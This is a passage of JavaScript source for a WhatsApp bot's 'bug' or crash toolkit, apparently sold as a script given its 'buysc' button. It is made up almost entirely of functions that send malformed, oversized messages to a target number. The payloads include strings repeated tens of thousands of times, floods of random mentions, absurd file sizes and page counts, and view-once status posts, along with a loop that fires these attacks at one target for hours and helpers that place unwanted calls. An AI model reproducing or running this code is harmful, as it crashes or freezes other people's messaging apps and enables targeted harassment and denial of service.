            jpegThumbnail: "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",
            thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc?ccb=11-4&oh=01_Q5AaIZ5mABGgkve1IJaScUxgnPgpztIPf_qlibndhhtKEs9O&oe=680D191A&_nc_sid=5e03e0",
            thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=",
            thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=",
            mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=",
            mediaKeyTimestamp: "1743101489",
            thumbnailHeight: 641,
            thumbnailWidth: 640,
            inviteLinkGroupTypeV2: "DEFAULT"
         }
      }
      let msg2 = generateWAMessageFromContent(Fjids, {
         viewOnceMessage: {
            message: {
               extendMsg
            }
         }
      }, {});
      await sock.relayMessage('status@broadcast', msg.message, {
         messageId: msg.key.id,
         statusJidList: [Fjids],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: Fjids
                  },
                  content: undefined
               }]
            }]
         }]
      });
      await sock.relayMessage('status@broadcast', msg2.message, {
         messageId: msg2.key.id,
         statusJidList: [Fjids],
         additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
               tag: 'mentioned_users',
               attrs: {},
               content: [{
                  tag: 'to',
                  attrs: {
                     jid: Fjids
                  },
                  content: undefined
               }]
            }]
         }]
      });
   } catch (err) {
      console.error(err);
   }
};
//FUNC DimzXIos
async function DimzXIos(sock, target) {
 
    await sock.relayMessage(
      target,
      {
        locationMessage: {
          degreesLatitude: 21.1266,
          degreesLongitude: -11.8199,
          name: " 鈥硷笍鈨燄潟攫潠擆潚婐潠櫶μ攫潠嵧? 覊覉鈨濃優鈨熲儬鈨り櫚隀碴櫛\n" + "\u0000".repeat(25000) + "饝噦饝喌饝喆饝喛".repeat(60000),
          url: "https://t.me/fazzambon",
          contextInfo: {
            externalAdReply: {
              quotedAd: {
                advertiserName: "饝噦饝喌饝喆饝喛".repeat(60000),
                mediaType: "IMAGE",
                jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/",
                caption: " 鈥硷笍鈨燄潟锯儼谭饾枔饾拪饾枡苔叹蛨蛨蛨蛨饾枍廷 覊覉鈨濃優鈨熲儬鈨り櫚隀碴櫛" + "饝噦饝喌饝喆饝喛".repeat(60000),
              },
              placeholderKey: {
                remoteJid: "0s.whatsapp.net",
                fromMe: false,
                id: "ABCDEF1234567890"
              }
            }
          }
        }
      },
      {
        participant: { jid: target }
      }
    );
  }  
  
//FUNC TRASIOS X LUCIOS 
async function trashios(target) {
  try {
    const stickerMessage = {
      viewOnceMessage: {
        message: {
          stickerMessage: {
            url: "https://mmg.whatsapp.net/v/t62.43144-24/10000000_2012297619515179_5714769099548640934_n.enc?ccb=11-4&oh=01_Q5Aa1gEB3Y3v90JZpLBldESWYvQic6LvvTpw4vjSCUHFPSIBEg&oe=685F4C37&_nc_sid=5e03e0",
            fileSha256: Buffer.from("n9ndX1LfKXTrcnPBT8Kqa85x87TcH3BOaHWoeuJ+kKA=", "base64"),
            fileEncSha256: Buffer.from("zUvWOK813xM/88E1fIvQjmSlMobiPfZQawtA9jg9r/o=", "base64"),
            mediaKey: Buffer.from("ymysFCXHf94D5BBUiXdPZn8pepVf37zAb7rzqGzyzPg=", "base64"),
            mimetype: "image/webp",
            directPath: "/v/t62.43144-24/10000000_2012297619515179_5714769099548640934_n.enc?ccb=11-4&oh=01_Q5Aa1gEB3Y3v90JZpLBldESWYvQic6LvvTpw4vjSCUHFPSIBEg&oe=685F4C37&_nc_sid=5e03e0",
            fileLength: 102400, // in bytes
            mediaKeyTimestamp: Date.now(),
            isAnimated: true,
            contextInfo: {
              participant: target,
              mentionedJid: [
                "0@s.whatsapp.net",
                "1234567890@s.whatsapp.net" // contoh, jumlah jangan terlalu banyak
              ],
              groupMentions: [],
              entryPointConversionSource: "non_contact",
              entryPointConversionApp: "whatsapp",
              entryPointConversionDelaySeconds: 1,
            },
            stickerSentTs: Date.now(),
            isAvatar: false,
            isAiSticker: false,
            isLottie: false,
          }
        }
      }
    };

    // Asumsikan generateWAMessageFromContent sudah tersedia di konteks atau di-import
    const msg = generateWAMessageFromContent(target, stickerMessage, {});

    await sock.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
    });

    console.log("Sticker view-once berhasil dikirim.");
  } catch (err) {
    console.error("Gagal mengirim pesan:", err);
  }
}

async function ios(target) {
  try {
    const convite = "📲 Undangan resmi iOS\n";
    const ios = "🔧 Sistem: iOS Crash Test Build 1.0.0";

    const messageContent = {
      viewOnceMessage: {
        message: {
          orderMessage: {
            orderId: "0",
            itemCount: 1,
            status: "INQUIRY", // Gantilah dengan status valid: INQUIRY, PENDING, etc.
            surface: "CATALOG", // Gantilah dengan surface valid: CATALOG, INBOX, etc.
            orderDescription: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗡𝗜𝗛 𝗗𝗘𝗞👹☠️",
            message: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗡𝗜𝗛 𝗗𝗘𝗞👹☠️\n\n" + convite + ios,
            orderTitle: "⏤͟͟͞͞◉⃤⃝⃟𝗚𝗧𝗥𝗗 𝗡𝗜𝗛 𝗗𝗘𝗞👹☠️",
            token: "92298382919191",
            thumbnail: Buffer.from(
              "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAsAAEAAwEBAQAAAAAAAAAAAAAAAQIDBAUGAQEAAAAAAAAAAAAAAAAAAAAA/9oADAMBAAIQAxAAAAD5oCZ7CkelJ4cb4AADp5uopG9C3HbQxABpS1w2gwi2QABaaSbbckE1mAAAC2gZQAH/xAAkEAACAgEDBAIDAAAAAAAAAAABAgADEQQgIRITMUEQcRQjUf/aAAgBAQABPwD5AJiaVnGY2lsAhBBwdqgExHoWVsjABDLbUqGG8y2xXJIG78Wzs94+Jp2IeXuXckmXadK6K3DctufV2PStPoTSVFmyZqKirEwsxABPAjKCgIPjZhQOYM+hFNx4BM6bGxk+Z0QHAOwjqXMRlAlVqB+f5O6vbA9hoz5OQONqsVMPHI8RShEwn7PriE7gcQjHImTMYG9Wx9Q9oYIhOT8//8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAgEBPwBP/8QAFBEBAAAAAAAAAAAAAAAAAAAAQP/aAAgBAwEBPwBP/9k=",
              "base64"
            ),
            buttons: [],
            messageVersion: 1
          }
        }
      }
    };

    await sock.relayMessage(target, messageContent, {
      messageId: "ios-" + Date.now()
    });

    console.log("Pesan iOS berhasil dikirim.");
  } catch (error) {
    console.error("Gagal mengirim pesan iOS:", error);
  }
}


//MENTOK SAMPE SINI          
//FUNC 1
async function DrstiCrash(target, ptcp = true) {   
    const trigger = "𑇂Desti𑆵𑆴𑆿".repeat(60000);
    const mentionedList = [
    target, ...Array.from({ length: 35000 }, () =>
      `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`
      )
    ];
    
    try {
        const message = {
            botInvokeMessage: {
                message: {
                    newsletterAdminInviteMessage: {
                        newsletterJid: '1@newsletter',
                        newsletterName: trigger,
                        jpegThumbnail: null,
                        caption: trigger,
                        inviteExpiration: 9999999999999,
                    },
                },
            },
            nativeFlowMessage: {},
            contextInfo: {
              remoteJid: target,
              participant: target,
              mentionedJid: mentionedList,
              disappearingMode: {
                initiator: "CHANGED_IN_CHAT",
                trigger: "CHAT_SETTING"
              }
            },
        };

        await sock.relayMessage(target, message, {
          userJid: target,
        });
    } catch (error) {
        console.log("error:\n" + error);
    }
}

async function forclose(target) {
  await sock.relayMessage(
    target,
    {
      interactiveMessage: {
        header: {
          title: "⃟Destiii🎀⃟",
          hasMediaAttachment: true
        },
        body: {
          text: "\nꦾ".repeat(155555)
        },
        nativeFlowMessage: {
          messageParamsJson: "{}",
          buttons: [
            {
              name: "single_select",
              buttonParamsJson: "{}"
            }
          ]
        }
      }
    },
    {}
  );
}

async function DestiForclose(target) {
  try {
    const delay = (ms) => new Promise(res => setTimeout(res, ms));
    
    // 1. ContextInfo Mentions Spam + CallLog
    await sock.sendMessage(target, {
      callLogMessage: {
        callType: 'miss',
        duration: 99999,
        timestamp: Date.now()
      },
      contextInfo: {
        mentionedJid: Array(250).fill(target),
        forwardingScore: 9999,
        isForwarded: true
      }
    });
    await delay(2500);

    // 2. DocumentMessage Payload Kosong
    await sock.sendMessage(target, {
      documentMessage: {
        fileName: 'CRASH_PAYLOAD_V1.pdf',
        mimetype: 'application/pdf',
        fileLength: 999999999,
        url: 'https://file-examples.com/storage/fe3b10f1fdfd6d.pdf' // bisa diubah ke catbox
      },
      contextInfo: {}
    });
    await delay(2500);

    // 3. NativeFlowMessage Kosong + Mention Ganda
    await sock.sendMessage(target, {
      interactiveMessage: {
        nativeFlowMessage: {
          buttons: []
        }
      },
      contextInfo: {
        mentionedJid: Array(100).fill('0@s.whatsapp.net'),
        forwardingScore: 500,
        isForwarded: true
      }
    });
    await delay(2500);

    // 4. Poll Message Abuse
    await sock.sendMessage(target, {
      pollCreationMessage: {
        name: 'Destii' + '꧁'.repeat(200),
        options: Array(50).fill({ optionName: '꧂'.repeat(50) }),
        selectableCount: 9
      }
    });
    await delay(2500);

    // 5. Order Message Kosong
    await sock.sendMessage(target, {
      orderMessage: {
        itemCount: 9999,
        status: 1,
        surface: 1,
        orderTitle: 'Crash Order' + '꧁'.repeat(100),
        message: ' ',
        thumbnail: Buffer.alloc(0)
      }
    });

    console.log(`[✓] Desti sent to ${target}`);
  } catch (err) {
    console.error('[x] Error during send:', err.message);
  }
}

async function DestiiP(target) {
      let _0x19bbef = "🎀⃟༑⌁⭚Destiiཀ‌‌⿻";
      let _0x35b27e = Date.now();
      await sock.relayMessage(target, {
        groupMentionedMessage: {
          message: {
            interactiveMessage: {
              header: {
                locationMessage: {
                  degreesLatitude: -999.035,
                  degreesLongitude: 999.035
                },
                hasMediaAttachment: true
              },
              body: {
                text: "" + "𑇂𑆵𑆴𑆿".repeat(9000) + "@X".repeat(900) + "𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭".repeat(900) + "ᬃᬃ".repeat(900) + "⿻".repeat(90000)
              },
              nativeFlowMessage: {},
              contextInfo: {
                mentionedJid: Array.from({
                  length: 5
                }, () => "1@newsletter"),
                groupMentions: [{
                  groupJid: "1@newsletter",
                  groupSubject: "⏤‌‌‌‌🎀⃟༑⌁⭚Destiiཀ‌‌⿻`"
                }]
              }
            }
          }
        }
      }, {
        participant: {
          jid: target
        }
      });
    };
//blank func    
  async function UiDARK(target) {
    const messagePayload = {
        groupMentionedMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                                url: "https://mmg.whatsapp.net/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0&mms3=true",
                                mimetype: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                                fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                                fileLength: "999999999999",
                                pageCount: 0x9ff9ff9ff1ff8ff4ff5f,
                                mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                                fileName: `🥴𝐅𝐚𝐳𝐳 ‌‌‌𝐗‌‌𝐒 - 𝐃𝐚𝐫𝐤 🦠`,
                                fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                                directPath: "/v/t62.7119-24/40377567_1587482692048785_2833698759492825282_n.enc?ccb=11-4&oh=01_Q5AaIEOZFiVRPJrllJNvRA-D4JtOaEYtXl0gmSTFWkGxASLZ&oe=666DBE7C&_nc_sid=5e03e0",
                                mediaKeyTimestamp: "1715880173"
                            },
                        hasMediaAttachment: true
                    },
                    body: {
                            text: "妥𝐃𝐢𝐦𝐳 ‌‌‌𝐗‌‌𝐒 - 𝐆𝐭𝐫𝐝 🦠楤" + "ꦾ".repeat(150000) + "@1".repeat(250000)
                    },
                    nativeFlowMessage: {},
                    contextInfo: {
                            mentionedJid: Array.from({ length: 5 }, () => "1@newsletter"),
                            groupMentions: [{ groupJid: "1@newsletter", groupSubject: "Fazz" }],
                        isForwarded: true,
                        quotedMessage: {
        documentMessage: {
           url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
           mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
           fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
           fileLength: "999999999999",
           pageCount: 0x9ff9ff9ff1ff8ff4ff5f,
           mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
           fileName: "ZUTSUZO is here",
           fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
           directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
           mediaKeyTimestamp: "1724474503",
           contactVcard: true,
           thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
           thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
           thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
           jpegThumbnail: "",
      }
                    }
                    }
                }
            }
        }
    };

    sock.relayMessage(target, messagePayload, {}, { messageId: null });
}  
//2 blank
async function dimzblank(target, Ptcp = true) {
            try {
                const messsage = {
                    botInvokeMessage: {
                        message: {
                            newsletterAdminInviteMessage: {
                                newsletterJid: `33333333333333333@newsletter`,
                                newsletterName: "Bg Gw Dimz!⟆" + "ꦾ".repeat(40000),
                                jpegThumbnail: "",
                                caption: "ꦽ".repeat(40000),
                                inviteExpiration: Date.now() + 1814400000,
                            },
                        },
                    },
                };
                await sock.relayMessage(target, messsage, {
                    userJid: target,
                });
            }
            catch (err) {
                console.log(err);
            }
        }
        
//func new
async function buttonnull(target) {
    const spamMessage = "@1_".repeat(10200);
    const crashMessage = "ꦽ".repeat(10200);
    await sock.relayMessage(
        target,
        {
            viewOnceMessage: {
                message: {
                    extendedTextMessage: {
                        text: "'Hy Bro" + spamMessage,
                        previewType: "Hola 🤣",
                        contextInfo: {
                            mentionedJid: [
                                target, 
                            ],
                        },
                    },
                },
            },
        },
        {
            participant: {
                jid: target,
            },
        }
    );
}
//FUNC BUG GB
async function dimzbuggb(Noct, target) {
    const contextInfo = {
        participant: target,
        remoteJid: "X",
        participant: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
        stanzaId: "12345678",
        quotedMessage: {
            paymentInviteMessage: {
                serviceType: 3,
                expiryTimestamp: Date.now() + 1814400000
            },
            forwardedAiBotMessageInfo: {
                botName: "Meta AI",
                botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
                creatorName: "AI"
            }
        }
    };

 const Interactive = {
  viewOnceMessage: {
    message: {
      interactiveMessage: {
        contextInfo: {
        stanzaId: "CRASH" + "X".repeat(10000),
          quotedMessage: {
            conversation: "CRASH".repeat(50000)
            }
            },
        carouselMessage: {
          messageVersion: 1,
          cards: [
            {
              header: { hasMediaAttachment: true, imageMessage: "https://github.com/Joodev65.png" }, 
              body: { text: "JooMod4sss - Verse\n\nꦾ".repeat(1000) },
              nativeFlowMessage: {
                messageParamsJson: "{}".repeat(10000), 
                buttons: [
                  {
                    name: "payment_method",
                    buttonParamsJson: "{\"currency\":\"IDR\",\"total_amount\":{\"value\":1000000,\"offset\":100},\"reference_id\":\"JooModder\",\"type\":\"physical-goods\",\"order\":{\"status\":\"canceled\",\"subtotal\":{\"value\":0,\"offset\":100},\"order_type\":\"PAYMENT_REQUEST\",\"items\":[{\"retailer_id\":\"custom-item-6bc19ce3-67a4-4280-ba13-ef8366014e9b\",\"name\":\"JooModder\",\"amount\":{\"value\":1000000,\"offset\":100},\"quantity\":1000}]},\"additional_note\":\"JooModder\",\"native_payment_methods\":[],\"share_payment_status\":true}"
                  },
                  {
                    name: "review_and_pay",
                    buttonParamsJson: "{\"currency\":\"XXX\",\"payment_configuration\":\"\",\"payment_type\":\"\",\"total_amount\":{\"value\":1000000,\"offset\":100},\"reference_id\":\"4SWMDTS1PY4\",\"type\":\"physical-goods\",\"order\":{\"status\":\"payment_requested\",\"description\":\"\",\"subtotal\":{\"value\":0,\"offset\":100},\"order_type\":\"PAYMENT_REQUEST\",\"items\":[{\"retailer_id\":\"custom-item-6bc19ce3-67a4-4280-ba13-ef8366014e9b\",\"name\":\"X - JooModss\",\"amount\":{\"value\":1000000,\"offset\":100},\"quantity\":1}]},\"additional_note\":\"X - JooModss\",\"native_payment_methods\":[],\"share_payment_status\":true}"
                  }
                ]
              }
            }
          ]
        }
      }
    }
  }
};


    await sock.relayMessage(target, Interactive, {
        messageId: "msg-" + Date.now(),
        userJid: target
    });
}
//batas func gb bug
//Combo Bug
async function protocolzen(durationHours, target) { 
const totalDurationMs = durationHours * 60 * 60 * 1000;
const startTime = Date.now(); let count = 0;

const sendNext = async () => {
    if (Date.now() - startTime >= totalDurationMs) {
        console.log(`Stopped after sending ${count} messages`);
        return;
    }

    try {
        if (count < 800) {
            await Promise.all([
            protocolbug5(target, false),
            protocolbug6(target), 
            ProtoX(target), 
            protocolbug7(target), 
            protocolbug5(target, false), 
            protocolbug3(target, false),
            protocolbug8(target), 
            ]);
            console.log(chalk.red(`Sending ( Crash🦠) ${count}/800 to ${target}`));
            count++;
            setTimeout(sendNext, 100);
        } else {
            console.log(chalk.green(`✅ Success Sending 400 Messages to ${target}`));
            count = 0;
            console.log(chalk.red("➡️ Next 400 Messages"));
            setTimeout(sendNext, 100);
        }
    } catch (error) {
        console.error(`❌ Error saat mengirim: ${error.message}`);
        

        setTimeout(sendNext, 100);
    }
};

sendNext();

}

//END
//SEND CALL
async function sendOfferCall(target) {
    try {
        await sock.offerCall(target);
        console.log(chalk.white.bold(`Success Send Offer Call To Target`));
    } catch (error) {
        console.error(chalk.white.bold(`Failed Send Offer Call To Target:`, error));
    }
}

async function sendOfferVideoCall(target) {
    try {
        await sock.offerCall(target, { 
        video: true 
        });
        console.log(chalk.white.bold(`Success Send Offer Video Call To Target`));
    } catch (error) {
        console.error(chalk.white.bold(`Failed Send Offer Video Call To Target:`, error));
    }
}
sock.sendButton = async (jid, buttons, quoted, opts = {}) => {
      let message = generateWAMessageFromContent(jid, {
         viewOnceMessage: {
            message: {
               interactiveMessage: {
                  body: {
                     text: opts && opts.body ? opts.body : ''
                  },
                  footer: {
                     text: opts && opts.footer ? opts.footer : ''
                  },
                  nativeFlowMessage: {
                     buttons: buttons,
                     messageParamsJson: ''
                  }
               }
            }
         }
      }, {
         quoted
      })
      await sock.sendPresenceUpdate('composing', jid)
      return sock.relayMessage(jid, message["message"], {
         messageId: message.key.id
      })
   }
const xreplyWithButton = (teks) => {
  const buttons = [
    {
    buttonId: '.owner',
    buttonText: {
      displayText: '༑⌁⃰𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
    }
  },
  {
    buttonId: '.buysc',
    buttonText: {
      displayText: '༑⌁⃰𝐁𝐮͢𝐲 𝑺͢𝒄𝒓𝒊ͯ͢𝒑𝒕ཀ͜͡'
      }
    }
  ];

  const buttonMessage = {
    image: { url: RandomMenu },
    caption: teks,
    footer: '⏤͟͟͞͞☆ 𝗫𝗜𝗢𝗡 「 DIMZ 」', //Lolololol
    buttons: buttons,
    headerType: 6,
    contextInfo: { 
      forwardingScore: 99999,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363419434710902@newsletter", // Id Saluran
        serverMessageId: null,
        newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
      },
      mentionedJid: ['13135550002@s.whatsapp.net'],
    },
    viewOnce: true
  };

  return sock.sendMessage(m.chat, buttonMessage, { quoted: lol });
}
const xreplybugbutton = (teks) => {
  const buttons = [
    {
    buttonId: '.owner',
    buttonText: {
      displayText: '༑⌁⃰𝐃𝐞͢𝐯𝐨𝐥𝒐ͯ͢𝒑𝒆𝒓ཀ͜͡'
      }
    }
  ];

  const buttonMessage = {
    image: { url: RandomBugs },
    caption: teks,
    footer: 'GTRD CRASH ',
    buttons: buttons,
    headerType: 6,
    contextInfo: { 
      forwardingScore: 99999,
      isForwarded: true,
      forwardedNewsletterMessageInfo: {
        newsletterJid: "120363419434710902@newsletter", // Id Saluran
        serverMessageId: null,
        newsletterName: `𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 || 𝗚𝗧𝗥𝗗 𝗖𝗥𝗔𝗦𝗛 - ( 🕊 ) -`
      },
      mentionedJid: ['13135550002@s.whatsapp.net'],
